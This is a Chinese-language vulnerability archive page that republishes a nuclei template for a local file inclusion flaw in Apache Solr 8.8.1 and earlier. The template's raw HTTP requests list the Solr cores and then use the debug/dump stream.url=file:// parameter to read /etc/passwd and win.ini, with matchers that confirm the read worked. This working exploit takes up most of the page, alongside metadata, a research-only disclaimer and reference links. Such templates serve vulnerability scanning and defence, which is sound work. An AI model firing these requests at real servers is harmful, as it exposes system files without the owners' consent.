---
title: 'apache-solr-file-read: Apache Solr <=8.8.1 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache Solr
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-file-read.yaml
biupoc_url: https://poc.biu.life/ti/t6m5v2MEfUbfpW81XDRiIKgFecKPV120xNgIVuvUKvceYziGEKmsvZTKi-jhDh6zi0g-RwLaVN7C91kbNpnVy3U9VCfEc1fmdSnskgtsjylN4BE
references:
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_solr_file_read/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-file-read.yaml
- https://www.youtube.com/watch?v=1ivuanFKLrw
- https://beaglesecurity.com/blog/vulnerability/apache-solr-arbitrary-file-read.html
- https://s4e.io/tools/apache-solr-arbitrary-file-read-vulnerability-scanner
- https://threatprotect.qualys.com/2021/03/18/apache-solr-arbitrary-file-read-vulnerability-zero-day/
- https://nsfocusglobal.com/apache-solr-arbitrary-file-read-and-ssrf-vulnerability-threat-alert/
- https://github.com/pdelteil/CVE-2021-27905.POC
- https://nvd.nist.gov/vuln/detail/CVE-2021-27905
- https://solr.apache.org/security.html
---

# apache-solr-file-read: Apache Solr <=8.8.1 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t6m5v2MEfUbfpW81XDRiIKgFecKPV120xNgIVuvUKvceYziGEKmsvZTKi-jhDh6zi0g-RwLaVN7C91kbNpnVy3U9VCfEc1fmdSnskgtsjylN4BE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache Solr
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Apache Solr versions prior to and including 8.8.1 are vulnerable to local file inclusion.

## PoC

```yaml
id: apache-solr-file-read

info:
  name: Apache Solr <=8.8.1 - Local File Inclusion
  author: DhiyaneshDk,philippedelteil
  severity: high
  description: Apache Solr versions prior to and including 8.8.1 are vulnerable to local file inclusion.
  reference:
    - https://twitter.com/Al1ex4/status/1382981479727128580
    - https://nsfocusglobal.com/apache-solr-arbitrary-file-read-and-ssrf-vulnerability-threat-alert/
    - https://twitter.com/sec715/status/1373472323538362371
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 3
  tags: apache,solr,lfi,vuln

http:
  - raw:
      - |
        GET /solr/admin/cores?wt=json HTTP/1.1
        Host: {{Hostname}}
        Accept-Language: en
        Connection: close
      - |
        GET /solr/{{core}}/debug/dump?stream.url=file:///../../../../../Windows/win.ini&param=ContentStream HTTP/1.1
        Host: {{Hostname}}
        Accept-Language: en
        Connection: close
      - |
        GET /solr/{{core}}/debug/dump?stream.url=file:///etc/passwd&param=ContentStream HTTP/1.1
        Host: {{Hostname}}
        Accept-Language: en
        Connection: close

    stop-at-first-match: true

    matchers-condition: or
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: regex
        regex:
          - "root:.*:0:0:"

    extractors:
      - type: regex
        name: core
        group: 1
        regex:
          - '"name"\:"(.*?)"'
        internal: true
# digest: 490a004630440220417b8742255aa140dafc68f37a608e18d468fb6bc96bf1e038a292b801067eb202202efdbf89c4c5a29bb929b191fefcbb003e2fae04b1761ca1d2ea6b6bd1d869ab:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_apache-solr-file-read-apache-solr-8-8-1-local-file-inclusion.yaml`](../../pocs/2025/2025_apache-solr-file-read-apache-solr-8-8-1-local-file-inclusion.yaml)


## 参考链接

- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_solr_file_read/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-solr-file-read.yaml
- https://www.youtube.com/watch?v=1ivuanFKLrw
- https://beaglesecurity.com/blog/vulnerability/apache-solr-arbitrary-file-read.html
- https://s4e.io/tools/apache-solr-arbitrary-file-read-vulnerability-scanner
- https://threatprotect.qualys.com/2021/03/18/apache-solr-arbitrary-file-read-vulnerability-zero-day/
- https://nsfocusglobal.com/apache-solr-arbitrary-file-read-and-ssrf-vulnerability-threat-alert/
- https://github.com/pdelteil/CVE-2021-27905.POC
- https://nvd.nist.gov/vuln/detail/CVE-2021-27905
- https://solr.apache.org/security.html
